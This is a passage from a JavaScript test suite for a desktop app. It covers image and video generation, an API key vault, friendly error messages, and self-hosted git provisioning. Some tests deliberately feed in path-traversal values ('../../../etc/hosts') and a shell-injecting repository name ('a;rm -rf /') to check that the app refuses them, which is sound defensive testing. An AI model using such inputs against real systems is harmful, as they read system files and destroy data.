    if (!listed.some((m) => m.file === res.receipt.file && m.prompt === 'a blue clinic reception')) throw new Error('the gallery lost the prompt')

    // A file whose sidecar is gone still appears — the asset existing is the fact that matters.
    fs.rmSync(abs + '.json', { force: true })
    const orphan = mediaMod.listMedia(PROJ).find((m) => m.file === res.receipt.file)
    if (!orphan) throw new Error('an asset with no sidecar vanished from the gallery')
    if (orphan.bytes !== fs.statSync(abs).size) throw new Error('an orphan asset must still report its real size')

    // Data URL for the thumbnail, and the path guard on delete.
    const durl = mediaMod.readMediaDataUrl(PROJ, res.receipt.file)
    if (!durl.ok || !durl.dataUrl.startsWith('data:image/png;base64,')) throw new Error('thumbnail data URL is wrong')
    const escape = mediaMod.deleteMedia(PROJ, '../../../etc/hosts')
    if (escape.ok) throw new Error('delete must refuse a path outside the generated folder')
    const gone = mediaMod.deleteMedia(PROJ, res.receipt.file)
    if (!gone.ok) throw new Error(`delete failed: ${gone.error}`)
    if (fs.existsSync(abs)) throw new Error('delete left the file behind')
    return 'real PNG on disk, sidecar carries the prompt, no overwrite, gallery is disk-backed + orphan-safe, delete is path-fenced'
  })

  await step('generate_image: the agent can make an artwork, but never in plan mode', async () => {
    const spec = agent.parseImageSpec('a calm blue clinic reception --size 16:9 --provider openai --model gpt-image-1')
    if (spec.prompt !== 'a calm blue clinic reception') throw new Error(`flags leaked into the prompt: "${spec.prompt}"`)
    if (spec.size !== '16:9' || spec.providerId !== 'openai' || spec.model !== 'gpt-image-1') throw new Error('flags were not read')
    const plain = agent.parseImageSpec('just a hero image of a pharmacy')
    if (plain.prompt !== 'just a hero image of a pharmacy') throw new Error('a plain sentence must survive intact')
    if (!plain.providerId) throw new Error('a plain sentence must still get a default service')

    const mediaMod = require(path.join(WORKDIR, 'main', 'media.js'))
    mediaMod.resetMediaUsage()
    const outDir = path.join(PROJ, 'assets', 'generated')
    const before = fs.existsSync(outDir) ? fs.readdirSync(outDir).length : 0

    // PLAN mode: describing is allowed, spending is not.
    events.length = 0
    writeScript(['I would add a hero image.\nACTION generate_image a hero image of a pharmacy', 'ACTION done Described it.'])
    await agent.startAgent({ projectPath: PROJ, instruction: 'add a hero image', mode: 'plan', provider: 'mock', newChat: true }, emit)
    const refused = byType('tool').find((e) => e.tool === 'generate_image')
    if (!refused || refused.ok !== false) throw new Error('plan mode must refuse to spend money on an image')
    if ((fs.existsSync(outDir) ? fs.readdirSync(outDir).length : 0) !== before) throw new Error('plan mode wrote a file anyway')

    // BUILD mode: it really generates, and the file is counted in the Build Receipt.
    events.length = 0
    writeScript(['Making the hero image now.\nACTION generate_image a hero image of a pharmacy', 'ACTION done Added the hero image.'])
    await agent.startAgent({ projectPath: PROJ, instruction: 'add a hero image', mode: 'build', provider: 'mock', newChat: true }, emit)
    const made = byType('tool').filter((e) => e.tool === 'generate_image')
    if (!made.length || !made[made.length - 1].ok) throw new Error(`generate_image failed: ${JSON.stringify(byType('error'))}`)
    const file = made[made.length - 1].detail
    if (!fs.existsSync(path.join(PROJ, file))) throw new Error(`the agent reported ${file} but nothing is there`)
    const receipt = byType('done')[0] && byType('done')[0].receipt
    if (!receipt) throw new Error('the run produced no receipt')
    if (!receipt.files.some((f) => f.path === file && f.bytesDelta > 0)) throw new Error('the generated image is missing from the Build Receipt')
    return `flags parsed cleanly, plan mode refused, build mode created ${file} and counted it on the receipt`
  })


  await step('Start from a photo: the registry is coherent and every capable model declares HOW', async () => {
    const reg = require(path.join(WORKDIR, 'shared', 'media.js'))
    let capable = 0
    for (const p of reg.MEDIA_PROVIDERS) {
      for (const m of p.models) {
        if (!m.acceptsSourceImage) {
          // The reverse must hold too, or a sourceKey sits there implying a capability we never offer.
          if (m.sourceKey) throw new Error(`${p.id}/${m.id} declares a sourceKey but not acceptsSourceImage`)
          continue
        }
        capable++
        // Replicate and fal go through the GENERIC pass-through, which posts whatever field it is
        // told to — those two MUST name the field, because a guess would 422 rather than degrade.
        if ((p.id === 'replicate' || p.id === 'fal') && !m.sourceKey) {
          throw new Error(`${p.id}/${m.id} accepts a photo but never says which input field it goes in`)
        }
        if (!reg.acceptsSource(p.id, m.id)) throw new Error(`acceptsSource() disagrees with the table for ${p.id}/${m.id}`)
      }
    }
    if (capable < 4) throw new Error(`only ${capable} models can start from a photo`)
    // A model with no declaration must never be treated as capable — that is what keeps the picker honest.
    if (reg.acceptsSource('replicate', 'black-forest-labs/flux-1.1-pro')) throw new Error('a non-editing model was reported as editing-capable')
    if (reg.acceptsSource('openai', 'a-model-nobody-has-heard-of')) throw new Error('an unknown model must not be reported as capable')
    // Both kinds are reachable: editing a photo AND animating one.
    if (!reg.sourceCapableProviders('image').length) throw new Error('no service can edit a photo')
    if (!reg.sourceCapableProviders('video').length) throw new Error('no service can animate a photo')
    // File-type gate
    for (const good of ['a.png', 'b.JPG', 'c.jpeg', 'd.webp']) if (!reg.isUsableSourceImage(good)) throw new Error(`${good} should be usable`)
    for (const bad of ['a.mp4', 'b.svg', 'c.txt', 'noextension']) if (reg.isUsableSourceImage(bad)) throw new Error(`${bad} must not be usable as a source`)
    return `${capable} models can start from a photo, all with a declared input path; non-capable models stay non-capable`
  })

  await step('Start from a photo: the bytes really reach the wire, and every bad pairing is refused free', async () => {
    const mediaMod = require(path.join(WORKDIR, 'main', 'media.js'))
    mediaMod.resetMediaUsage()
    mediaMod.setMediaCap(0)
    const outDir = path.join(PROJ, 'assets', 'generated')
    const count = () => (fs.existsSync(outDir) ? fs.readdirSync(outDir).filter((f) => !f.endsWith('.json')).length : 0)

    // Make a real source picture first.
    const base = await mediaMod.generate({ projectPath: PROJ, kind: 'image', providerId: 'mock-media', model: 'mock-image', prompt: 'a plain wall' })
    if (!base.ok) throw new Error(`could not create the source image: ${base.error}`)
    const srcRel = base.receipt.file
    const srcBytes = fs.statSync(path.join(PROJ, srcRel)).size

    // ---- refusals, all of which must cost nothing ----
    const before = count()
    const wrongModel = await mediaMod.generate({
      projectPath: PROJ, kind: 'image', providerId: 'mock-media', model: 'mock-image', prompt: 'make it blue', sourceFile: srcRel
    })
    if (wrongModel.ok) throw new Error('a model that cannot take a photo must refuse one')
    if (!/cannot start from a photo/i.test(wrongModel.error)) throw new Error(`unclear refusal: ${wrongModel.error}`)

    const notAnImage = await mediaMod.generate({
      projectPath: PROJ, kind: 'image', providerId: 'mock-media', model: 'mock-edit', prompt: 'x', sourceFile: 'assets/generated/clip.mp4'
    })
    if (notAnImage.ok || !/PNG, JPG or WebP/i.test(notAnImage.error)) throw new Error(`a video is not a starting picture: ${notAnImage.error}`)

    const missing = await mediaMod.generate({
      projectPath: PROJ, kind: 'image', providerId: 'mock-media', model: 'mock-edit', prompt: 'x', sourceFile: 'assets/generated/does-not-exist.png'
    })
    if (missing.ok || !/could not read/i.test(missing.error)) throw new Error(`a missing source must say so: ${missing.error}`)

    // The path guard applies to the SOURCE too — reading an arbitrary file off the disk and posting
    // it to a third party would be the worst possible bug in this feature.
    const escape = await mediaMod.generate({
      projectPath: PROJ, kind: 'image', providerId: 'mock-media', model: 'mock-edit', prompt: 'x', sourceFile: '../../../../etc/hosts'
    })
    if (escape.ok) throw new Error('a source image outside the project must be refused')

    if (count() !== before) throw new Error('a refused edit must not leave a file behind')

    // ---- the real thing: bytes arrive at the adapter ----
    const logFile = path.join(WORKDIR, 'media-wire.json')
    process.env.STUDIO_MOCK_MEDIA_LOG = logFile
    const edited = await mediaMod.generate({
      projectPath: PROJ, kind: 'image', providerId: 'mock-media', model: 'mock-edit', prompt: 'make the wall blue', sourceFile: srcRel
    })
    if (!edited.ok) throw new Error(`edit failed: ${edited.error}`)
    const wire = JSON.parse(fs.readFileSync(logFile, 'utf8'))
    if (wire.sourceBytes !== srcBytes) throw new Error(`the adapter got ${wire.sourceBytes} bytes, the file is ${srcBytes}`)
    if (wire.sourceMime !== 'image/png') throw new Error(`wrong mime on the wire: ${wire.sourceMime}`)
    // The result records what it was made FROM — otherwise an edit is indistinguishable from a
    // fresh generation the moment it lands in the folder.
    if (edited.receipt.sourceFile !== srcRel) throw new Error('the receipt does not record the source photo')
    const side = JSON.parse(fs.readFileSync(path.join(PROJ, edited.receipt.file) + '.json', 'utf8'))
    if (side.sourceFile !== srcRel) throw new Error('the sidecar does not record the source photo')

    // ---- animating the same photo into a video ----
    const animated = await mediaMod.generate({
      projectPath: PROJ, kind: 'video', providerId: 'mock-media', model: 'mock-animate', prompt: 'slow pan', sourceFile: srcRel, seconds: 4
    })
    if (!animated.ok) throw new Error(`animate failed: ${animated.error}`)
    if (animated.receipt.kind !== 'video') throw new Error('animating a photo must produce a video')
    const wire2 = JSON.parse(fs.readFileSync(logFile, 'utf8'))
    if (wire2.sourceBytes !== srcBytes) throw new Error('the photo did not reach the video adapter')
    delete process.env.STUDIO_MOCK_MEDIA_LOG

    // Cleanup so the gallery test's expectations stay stable.
    for (const f of [srcRel, edited.receipt.file, animated.receipt.file]) mediaMod.deleteMedia(PROJ, f)
    return `${srcBytes} B of real PNG reached both the edit and the animate adapters; 4 bad pairings refused before any spend`
  })


  await step('Key vault: an unreadable vault is never mistaken for an empty one (and never overwritten)', async () => {
    /* Found by live testing on 2026-08-12, not by reading the code. A helper read the vault under a
       different app name, macOS handed it a different Keychain entry, decryptString threw — and the
       swallowed error presented as "no API key set" for keys that were sitting right there. The
       destructive half is worse: setApiKey merges into whatever readAll() returned, so merging into
       {} rewrites the file with ONLY the newest key and silently destroys the rest. */
    const vault = require(path.join(WORKDIR, 'main', 'keyvault.js'))
    const { app: electronApp } = require('electron')
    const file = path.join(electronApp.getPath('userData'), 'atomic-studio-keys.bin')

    // A fresh install: empty, not broken.
    fs.rmSync(file, { force: true })
    if (vault.vaultStatus() !== 'empty') throw new Error('a fresh install must report "empty"')

    // Normal round-trip, and a second key must not evict the first.
    let res = vault.setApiKey('replicate', 'r8_test_value_one')
    if (!res.ok) throw new Error(`saving into an empty vault must work: ${res.error}`)
    res = vault.setApiKey('fal', 'fal_test_value_two')
    if (!res.ok) throw new Error(`saving a second key must work: ${res.error}`)
    if (vault.getApiKey('replicate') !== 'r8_test_value_one') throw new Error('the second save evicted the first key')
    if (vault.vaultStatus() !== 'ok') throw new Error('a readable vault must report "ok"')

    // Now make it undecryptable, exactly as a wrong Keychain identity would.
    fs.writeFileSync(file, Buffer.from('v10this-is-not-decryptable-by-this-process', 'utf8'))
    if (vault.vaultStatus() !== 'unreadable') throw new Error('a vault that will not open must report "unreadable", not "empty"')
    if (vault.hasApiKey('replicate')) throw new Error('an unreadable vault cannot report a usable key')

    // THE important assertion: saving must REFUSE rather than clobber the credentials it cannot read.
    const before = fs.readFileSync(file)
    const refused = vault.setApiKey('openai', 'sk-would-destroy-the-others')
    if (refused.ok) throw new Error('saving into an unreadable vault must refuse — it would erase the other keys')
    if (!/erase|unlock/i.test(refused.error)) throw new Error(`the refusal must explain the risk: ${refused.error}`)
    if (!fs.readFileSync(file).equals(before)) throw new Error('a refused save must leave the existing vault byte-for-byte untouched')

    // Recovering by deleting the file works, and does not carry the broken state forward.
    fs.rmSync(file, { force: true })
    if (vault.vaultStatus() !== 'empty') throw new Error('deleting the vault must return it to "empty"')
    if (!vault.setApiKey('openai', 'sk-fresh-start').ok) throw new Error('a fresh vault must accept a key again')
    fs.rmSync(file, { force: true })
    return 'empty ≠ unreadable; two keys coexist; an unreadable vault refuses the write and is left byte-identical'
  })

  await step('Media errors: 429 tells credit-exhausted apart from rate-limited', async () => {
    /* Live testing again: Google answers "your prepayment credits are depleted" with 429, and the
       first version of this mapping told that user to "wait a moment and try again" — advice that can
       never succeed. The two halves of 429 need opposite actions, so the body decides. */
    const reg = require(path.join(WORKDIR, 'shared', 'media.js'))
    const googleBody = JSON.stringify({
      error: { code: 429, message: 'Your prepayment credits are depleted. Please go to AI Studio to manage your project and billing.', status: 'RESOURCE_EXHAUSTED' }
    })
    const outOfCredit = reg.describeMediaError('Google (Gemini)', 429, googleBody)
    if (!/out of credit/i.test(outOfCredit)) throw new Error(`a depleted account must be named as such: ${outOfCredit}`)
    if (/wait a moment/i.test(outOfCredit)) throw new Error('a depleted account must NOT be told to wait — waiting can never fix it')
    if (!/will not clear this/i.test(outOfCredit)) throw new Error('the message should say waiting will not help')

    // A genuine rate limit still gets the "wait" advice, which for that case is correct.
    const throttled = reg.describeMediaError('OpenAI', 429, JSON.stringify({ error: { message: 'Rate limit reached for requests' } }))
    if (!/rate-limiting/i.test(throttled) || !/try again/i.test(throttled)) throw new Error(`a real rate limit should still say wait: ${throttled}`)
    return 'a depleted account is told to top up, a throttled one is told to wait — from the body, not the status code'
  })


  await step('No terminal: the message says WHY and what still works (never a raw module error)', async () => {
    /* The Windows build ships without node-pty on purpose — it is a native module with no Windows
       prebuilt that cannot be compiled from the Mac these builds are made on. The raw failure is
       "Cannot find module 'node-pty'", which tells a non-coder nothing: not whether their install is
       broken, not whether it is fixable, not what still works. */
    const pty = require(path.join(WORKDIR, 'main', 'pty.js'))

    const win = pty.describeNoTerminal(true, 'win32', "Cannot find module 'node-pty'")
    if (/node-pty|MODULE_NOT_FOUND|Cannot find module/i.test(win)) throw new Error(`the module name leaked into the user's message: ${win}`)
    if (!/not included in this Windows build/i.test(win)) throw new Error('a Windows build must say the terminal was never included')
    if (!/agent still runs commands/i.test(win)) throw new Error('it must say what still works, or the app reads as broken')
    // It must NOT offer a fix that cannot work — there is nothing this user can do about it.
    if (/rebuild:native/i.test(win)) throw new Error('a missing-by-design terminal must not suggest a rebuild that cannot help')

    // Same situation on a Mac is still "not included", but without blaming Windows.
    const mac = pty.describeNoTerminal(true, 'darwin', "Cannot find module 'node-pty'")
    if (/Windows/i.test(mac)) throw new Error(`a mac build must not blame Windows: ${mac}`)

    // Present-but-broken is a DIFFERENT situation with an actionable fix, so it keeps the detail.
    const broken = pty.describeNoTerminal(false, 'darwin', 'NODE_MODULE_VERSION 127 vs 125')
    if (!/rebuild:native/i.test(broken)) throw new Error('a fixable failure must name the fix')
    if (!/NODE_MODULE_VERSION/.test(broken)) throw new Error('a fixable failure should keep the technical detail for whoever fixes it')
    if (/not included in this build/i.test(broken)) throw new Error('a broken module must not be described as absent by design')
    return 'missing-by-design vs broken are told apart; no raw module error, no fix that cannot work, and it says what still works'
  })

  // ---------- self-hosted git provisioning ----------
  const prov = require(path.join(WORKDIR, 'main', 'git-provision.js'))
  const PROV_DIR = path.join(WORKDIR, 'gitserver')
  const PROV_SSH = path.join(WORKDIR, 'fake-ssh-prov.sh')

  /** Write a fake ssh that fails the way real ssh fails: exit 255 with a message on stderr. */
  function fakeSshFailing(message) {
    fs.writeFileSync(PROV_SSH, `#!/bin/sh\necho ${JSON.stringify(message)} >&2\nexit 255\n`)
    fs.chmodSync(PROV_SSH, 0o755)
    process.env.STUDIO_SSH_BIN = PROV_SSH
    process.env.GIT_SSH_COMMAND = PROV_SSH
  }
  /**
   * Write a fake ssh that connects: run the final argument locally, like the company-server fake.
   *
   * Sets BOTH env vars, not just STUDIO_SSH_BIN: `preflight`/`createBareRepo` go through
   * `remote.ts`'s `sshRun`, which honours STUDIO_SSH_BIN — but `gitPush`/`gitRemoteAdd` run
   * a real `git` process (`git-exec.ts`), which only ever looks at `ssh`/GIT_SSH_COMMAND, has
   * never heard of STUDIO_SSH_BIN, and would otherwise try to really dial `git.example`. git's
   * own `env` is `{ ...process.env, … }` (`execStream` in terminal.ts), so setting
   * GIT_SSH_COMMAND here is enough — no code changes needed in git-core.ts for `git push` to
   * land on the SAME local fake bare repo that `createBareRepo` created via `sshRun`.
   */
  function fakeSshWorking() {
    fs.writeFileSync(PROV_SSH, '#!/bin/sh\nfor last; do :; done\nexec sh -c "$last"\n')
    fs.chmodSync(PROV_SSH, 0o755)
    process.env.STUDIO_SSH_BIN = PROV_SSH
    process.env.GIT_SSH_COMMAND = PROV_SSH
  }

  await step('preflight: ssh exit 255 is told apart from a command that actually ran', async () => {
    fs.mkdirSync(PROV_DIR, { recursive: true })
    const server = { host: 'git.example', sshUser: 'git', root: PROV_DIR }

    fakeSshFailing('ssh: connect to host git.example port 22: Connection refused')
    const unreachable = await prov.preflight(server)
    if (unreachable.ok) throw new Error('a refused connection must not pass preflight')
    if (unreachable.remedy?.kind !== 'unreachable') throw new Error(`expected unreachable, got ${unreachable.remedy?.kind}`)
    if (unreachable.steps[0].id !== 'reach' || unreachable.steps[0].ok) throw new Error('reach must be the failing step')

    fakeSshFailing('git@git.example: Permission denied (publickey).')
    const denied = await prov.preflight(server)
    if (denied.ok) throw new Error('a refused key must not pass preflight')
    if (denied.remedy?.kind !== 'no-key' && denied.remedy?.kind !== 'key-refused')
      throw new Error(`expected a key remedy, got ${denied.remedy?.kind}`)
    // Reaching the host SUCCEEDED here — that is the whole point of splitting the two.
    if (!denied.steps.find((s) => s.id === 'reach')?.ok) throw new Error('a key refusal proves the host was reached')

    fakeSshFailing('@@@@ WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED! @@@@')
    const changed = await prov.preflight(server)
    if (changed.remedy?.kind !== 'host-key-changed') throw new Error(`expected host-key-changed, got ${changed.remedy?.kind}`)

    fakeSshWorking()
    const good = await prov.preflight(server)
    if (!good.ok) throw new Error(`a reachable, writable server with git should pass: ${JSON.stringify(good.steps)}`)
    if (good.steps.length !== 4) throw new Error(`expected 4 steps, got ${good.steps.length}`)

    const notWritable = await prov.preflight({ ...server, root: '/no/such/dir/xyz' })
    if (notWritable.ok) throw new Error('a missing root must fail')
    if (notWritable.remedy?.kind !== 'not-writable') throw new Error(`expected not-writable, got ${notWritable.remedy?.kind}`)
    return 'unreachable / key-refused / host-key-changed / not-writable are four distinct answers'
  })

  await step('repo names: validated AND quoted, and planRepo touches nothing', async () => {
    const server = { host: 'git.example', sshUser: 'git', root: '/srv/atomic/git' }

    for (const bad of ['../escape', 'has space', 'a;rm -rf /', '', '.', '..', 'x'.repeat(65), 'repo.lock', 'a/b']) {
      if (prov.validRepoName(bad)) throw new Error(`accepted a bad name: ${JSON.stringify(bad)}`)
    }
    for (const good of ['my-app', 'studio', 'a.b_c-1', 'X']) {
      if (!prov.validRepoName(good)) throw new Error(`rejected a good name: ${good}`)
    }

    const plan = prov.planRepo(server, 'my-app')
    if (plan.url !== 'ssh://git@git.example/srv/atomic/git/my-app.git') throw new Error(plan.url)
    if (!/git init --bare '\/srv\/atomic\/git\/my-app\.git'/.test(plan.command)) throw new Error(plan.command)

    // A non-default port must appear in the URL or the clone silently goes to 22.
    const alt = prov.planRepo({ ...server, port: 2222 }, 'my-app')
    if (alt.url !== 'ssh://git@git.example:2222/srv/atomic/git/my-app.git') throw new Error(alt.url)

    // planRepo must not run ssh. Point STUDIO_SSH_BIN at a script that leaves a trace if called.
    const TRIP = path.join(WORKDIR, 'ssh-tripwire.sh')
    const TRIPPED = path.join(WORKDIR, 'tripped')
    fs.writeFileSync(TRIP, `#!/bin/sh\ntouch ${JSON.stringify(TRIPPED)}\nexit 0\n`)
    fs.chmodSync(TRIP, 0o755)
    const prevBin = process.env.STUDIO_SSH_BIN
    process.env.STUDIO_SSH_BIN = TRIP
    prov.planRepo(server, 'another')
    await sleep(150)
    process.env.STUDIO_SSH_BIN = prevBin
    if (fs.existsSync(TRIPPED)) throw new Error('planRepo invoked ssh — the confirmation screen would be a lie')

    let threw = false
    try { prov.planRepo(server, '../escape') } catch { threw = true }
    if (!threw) throw new Error('planRepo must refuse an invalid name rather than build a path from it')
    return 'bad names rejected, port carried into the URL, path single-quoted, zero ssh calls'
  })

  await step('createBareRepo: refuses a name already taken, and audits the one it creates', async () => {
    fs.mkdirSync(PROV_DIR, { recursive: true })
    fakeSshWorking()
    const server = { host: 'git.example', sshUser: 'git', root: PROV_DIR }

    const made = await prov.createBareRepo(server, 'fresh-app')
    if (!made.ok) throw new Error(made.error)
    if (!fs.existsSync(path.join(PROV_DIR, 'fresh-app.git', 'HEAD'))) throw new Error('no bare repo on disk')
    if (made.url !== `ssh://git@git.example${PROV_DIR}/fresh-app.git`) throw new Error(made.url)

    // The dangerous case: the directory is already there. git init --bare would SUCCEED.
    const again = await prov.createBareRepo(server, 'fresh-app')
    if (again.ok) throw new Error('a second create on the same name must be refused, not silently reused')
    if (!/already exists/i.test(again.error || '')) throw new Error(`unhelpful error: ${again.error}`)

    const bad = await prov.createBareRepo(server, 'a;rm -rf /')
    if (bad.ok) throw new Error('an invalid name must be refused')

    const entries = auditMod.auditTail(50)
    if (!entries.some((e) => e.event === 'git-provision-create' && /fresh-app\.git/.test(e.detail)))
      throw new Error("creating a repository on someone else's server must leave an audit entry")
    return 'creates once, refuses the retake, refuses a shell-injecting name, audits the write'
  })

  await step('ensureKey: creates one dedicated key, reuses it, never touches the default identities', async () => {
    const FAKE_HOME = path.join(WORKDIR, 'home')
    fs.mkdirSync(path.join(FAKE_HOME, '.ssh'), { recursive: true })
    // A pre-existing default identity that must survive untouched.
    fs.writeFileSync(path.join(FAKE_HOME, '.ssh', 'id_ed25519'), 'DO NOT TOUCH\n')
    const prevHome = process.env.HOME
    process.env.HOME = FAKE_HOME
    try {
      const first = await prov.ensureKey()
      if (!first.created) throw new Error('the first call should create the key')
      if (!first.path.startsWith(FAKE_HOME)) throw new Error(`key escaped the fake home: ${first.path}`)
      if (first.path.includes('~')) throw new Error('the stored path must be absolute, never a tilde')
      if (!/^ssh-ed25519 AAAA/.test(first.publicKey)) throw new Error(`not an ed25519 public key: ${first.publicKey}`)
      if (!fs.existsSync(first.path)) throw new Error('private key missing')

      const before = fs.readFileSync(first.path, 'utf8')
      const second = await prov.ensureKey()
      if (second.created) throw new Error('the second call must reuse, not regenerate')
      if (fs.readFileSync(first.path, 'utf8') !== before) throw new Error('the private key was rewritten')
      if (second.publicKey !== first.publicKey) throw new Error('public key changed between calls')

      if (fs.readFileSync(path.join(FAKE_HOME, '.ssh', 'id_ed25519'), 'utf8') !== 'DO NOT TOUCH\n')
        throw new Error("the user's default identity was modified")
    } finally {
      if (prevHome === undefined) delete process.env.HOME
      else process.env.HOME = prevHome
    }
    return 'one dedicated key, idempotent, absolute path, default identities untouched'
  })

  await step('publish: plan then run; an empty folder wires origin without pushing', async () => {
    fakeSshWorking()
    const server = { host: 'git.example', sshUser: 'git', root: PROV_DIR }
    const gitCore = require(path.join(WORKDIR, 'main', 'git-core.js'))

    // Real folders, NOT under WORKDIR: WORKDIR (apps/desktop/.agent-test) sits INSIDE this very
    // repo, so a subfolder with no .git of its own is still "isRepo: true" — git walks up and
    // finds ATOMICStudio's own .git. Every other "plain, non-repo folder" in this suite uses
    // os.tmpdir() for exactly this reason (see the `truly outside any repo` folders elsewhere in
    // this file); a folder under WORKDIR would make willInit false and fail the assertion below
    // for a reason that has nothing to do with publishPlan.
    const scratch = fs.mkdtempSync(path.join(require('node:os').tmpdir(), 'atomic-publish-'))

    // --- a folder with files ---
    const withFiles = path.join(scratch, 'proj-files')
    fs.mkdirSync(withFiles, { recursive: true })
    fs.writeFileSync(path.join(withFiles, 'index.html'), '<h1>hi</h1>\n')

    const plan = await prov.publishPlan(server, withFiles, 'has-files')
    if (!plan.preflight.ok) throw new Error(JSON.stringify(plan.preflight.steps))
    if (!plan.willInit) throw new Error('a plain folder needs git init')
    if (!plan.willCommit) throw new Error('a folder with files needs an initial commit')
    if (!/git init --bare/.test(plan.command)) throw new Error(plan.command)
    if (fs.existsSync(path.join(PROV_DIR, 'has-files.git'))) throw new Error('publishPlan created the repo — it must only plan')

    const ran = await prov.publishRun(server, withFiles, 'has-files')
    if (!ran.ok) throw new Error(ran.error)
    if (!ran.pushed) throw new Error('a folder with files should have pushed')
    const remotes = await gitCore.gitRemotes(withFiles)
    // GitRemote has fetchUrl/pushUrl, not `.url` — `gitRemotes` reports a name and its two URLs
    // separately (see git-core.ts:836) since `set-url` can in principle diverge them.
    if (!remotes.some((r) => r.name === 'origin' && r.fetchUrl === ran.url)) throw new Error(JSON.stringify(remotes))

    // --- an empty folder ---
    const empty = path.join(scratch, 'proj-empty')
    fs.mkdirSync(empty, { recursive: true })
    const emptyRan = await prov.publishRun(server, empty, 'is-empty')
    if (!emptyRan.ok) throw new Error(emptyRan.error)
    if (emptyRan.pushed) throw new Error('an empty folder has no commits and must not claim to have pushed')
    const emptyRemotes = await gitCore.gitRemotes(empty)
    if (!emptyRemotes.some((r) => r.name === 'origin')) throw new Error('origin should still be wired')
    return 'plan writes nothing; files → init+commit+push; empty → origin wired, nothing pushed'
  })

  await step('publish: a folder containing only an empty subdirectory has nothing to commit — not an error', async () => {
    fakeSshWorking()
    const server = { host: 'git.example', sshUser: 'git', root: PROV_DIR }
    const gitCore = require(path.join(WORKDIR, 'main', 'git-core.js'))
    const scratch = fs.mkdtempSync(path.join(require('node:os').tmpdir(), 'atomic-publish-'))

    // The exact defect this proves: the old `hasAnyFile` counted ANY directory entry other than
    // `.git` as "a file", and an empty subdirectory IS a directory entry — but `git add -A` never
    // stages an empty directory, so git genuinely has nothing to commit here. Before this fix,
    // `publishRun` sailed past its "anything to commit?" check, `gitCommit` correctly found
    // nothing, and `gitPush` then failed outright because the brand-new repo had no commits at
    // all: the caller got `{ ok: false, pushed: false, error: <raw git error> }` even though
    // `createBareRepo`/`gitInit`/`gitRemoteAdd` had all already succeeded. This asserts the
    // graceful outcome a truly-empty folder already got — `{ ok: true, pushed: false }` with
    // `origin` wired — which the OLD code would have failed on both counts (ok:false, no error
    // asserted here) and the plan's `willCommit` would have wrongly said true.
    const onlyEmptyDir = path.join(scratch, 'proj-empty-subdir')
    fs.mkdirSync(path.join(onlyEmptyDir, 'empty-subfolder'), { recursive: true })

    const plan = await prov.publishPlan(server, onlyEmptyDir, 'is-empty-subdir')
    if (plan.willCommit) throw new Error('an empty subdirectory has nothing for git to stage — the plan must say willCommit:false')

    const ran = await prov.publishRun(server, onlyEmptyDir, 'is-empty-subdir')
    if (!ran.ok) throw new Error(`an empty-subdirectory-only folder must publish gracefully, not error: ${ran.error}`)
    if (ran.pushed) throw new Error('nothing was committed, so nothing should have been pushed')
    const remotes = await gitCore.gitRemotes(onlyEmptyDir)
    if (!remotes.some((r) => r.name === 'origin')) throw new Error('origin should still be wired even though nothing was pushed')
    return 'a folder containing only an empty subdirectory publishes as ok:true, pushed:false — origin wired, no raw git error'
  })

  await step('git server config: written where the forge already reads it, and merged not clobbered', async () => {
    const forgeAtomic = require(path.join(WORKDIR, 'main', 'forge-atomic.js'))
    const CFG = path.join(WORKDIR, 'atomic-forge.json')
    process.env.STUDIO_ATOMIC_FORGE = CFG
    fs.rmSync(CFG, { force: true })

    const saved = forgeAtomic.saveServerConfig({ host: 'git.example', sshUser: 'git', root: '/srv/atomic/git', port: 2222, keyPath: '/abs/key' })
    if (!saved.ok) throw new Error(saved.error)

    // It must land in the SAME file the forge reads, so the dropdown and repo list light up.
    const back = forgeAtomic.serverConfig()
    if (!back || back.host !== 'git.example' || back.port !== 2222) throw new Error(JSON.stringify(back))
    if (String(back.keyPath).includes('~')) throw new Error('keyPath must be stored absolute')

    // Saving must not destroy a repo list the control plane or a previous session wrote.
    fs.writeFileSync(CFG, JSON.stringify({ ...JSON.parse(fs.readFileSync(CFG, 'utf8')), repos: [{ name: 'keepme' }] }))
    forgeAtomic.saveServerConfig({ host: 'git2.example', sshUser: 'git', root: '/srv/atomic/git' })
    const merged = JSON.parse(fs.readFileSync(CFG, 'utf8'))
    if (!merged.repos || merged.repos[0].name !== 'keepme') throw new Error('saving the server wiped the repo list')
    if (merged.host !== 'git2.example') throw new Error('the new host did not land')
    return 'one file, merged not clobbered, absolute keyPath'
  })

  await step('git server config: managed seat refuses at the source, not just at IPC', async () => {
    const forgeAtomic = require(path.join(WORKDIR, 'main', 'forge-atomic.js'))
    const policyMod = require(path.join(WORKDIR, 'main', 'policy.js'))
    const CFG = path.join(WORKDIR, 'atomic-forge-managed.json')
    process.env.STUDIO_ATOMIC_FORGE = CFG
    fs.rmSync(CFG, { force: true })

    // A managed seat: identityRequired() is driven off the enterprise-policy file's idp block,
    // and this suite already points STUDIO_ENTERPRISE_POLICY at a fixture for other steps — set
    // and restore it here so no later step inherits a managed seat.
    const policyFile = path.join(WORKDIR, 'managed-seat-policy.json')
    fs.writeFileSync(policyFile, JSON.stringify({ idp: { issuer: 'https://idp.example', clientId: 'studio', controlPlane: 'https://cp.example' } }))
    const prevEnv = process.env.STUDIO_ENTERPRISE_POLICY
    process.env.STUDIO_ENTERPRISE_POLICY = policyFile
    try {
      policyMod.resetPolicyCache()
      if (!policyMod.identityRequired()) throw new Error('fixture did not produce a managed seat')

      // Refusal alone is not enough to prove the guard: a caller that ignored the return value
      // and read the file back would see whether it was actually written. Assert both.
      const result = forgeAtomic.saveServerConfig({ host: 'sneaky.example', sshUser: 'git', root: '/srv/atomic/git' })
      if (result.ok) throw new Error('saveServerConfig must refuse on a managed seat')
      if (!/organisation manages/i.test(result.error || '')) throw new Error(`unexpected refusal message: ${result.error}`)
      if (fs.existsSync(CFG)) throw new Error('a refused save must not create the config file')
    } finally {
      if (prevEnv === undefined) delete process.env.STUDIO_ENTERPRISE_POLICY
      else process.env.STUDIO_ENTERPRISE_POLICY = prevEnv
      policyMod.resetPolicyCache()
    }
    return 'managed seat: saveServerConfig refuses before writing, unmanaged env restored'
  })

  await step('clone URLs: a non-default SSH port survives, and the server’s own URL always wins', async () => {
    /**
     * TWO WAYS THE PORT USED TO GO MISSING, and both produced the same unreadable failure — a clone
     * that dialled 22, hit whatever was (or was not) there, and reported something about the
     * transport rather than the port.
     *
     *  1. `atomicCloneUrl` rebuilt the URL from host + root and never emitted `:port`, so
     *     PUBLISHING a repo (which got it right) and CLONING the same repo disagreed about its
     *     address.
     *  2. The control-plane catalogue returns `url` per repository — built by the server, which is
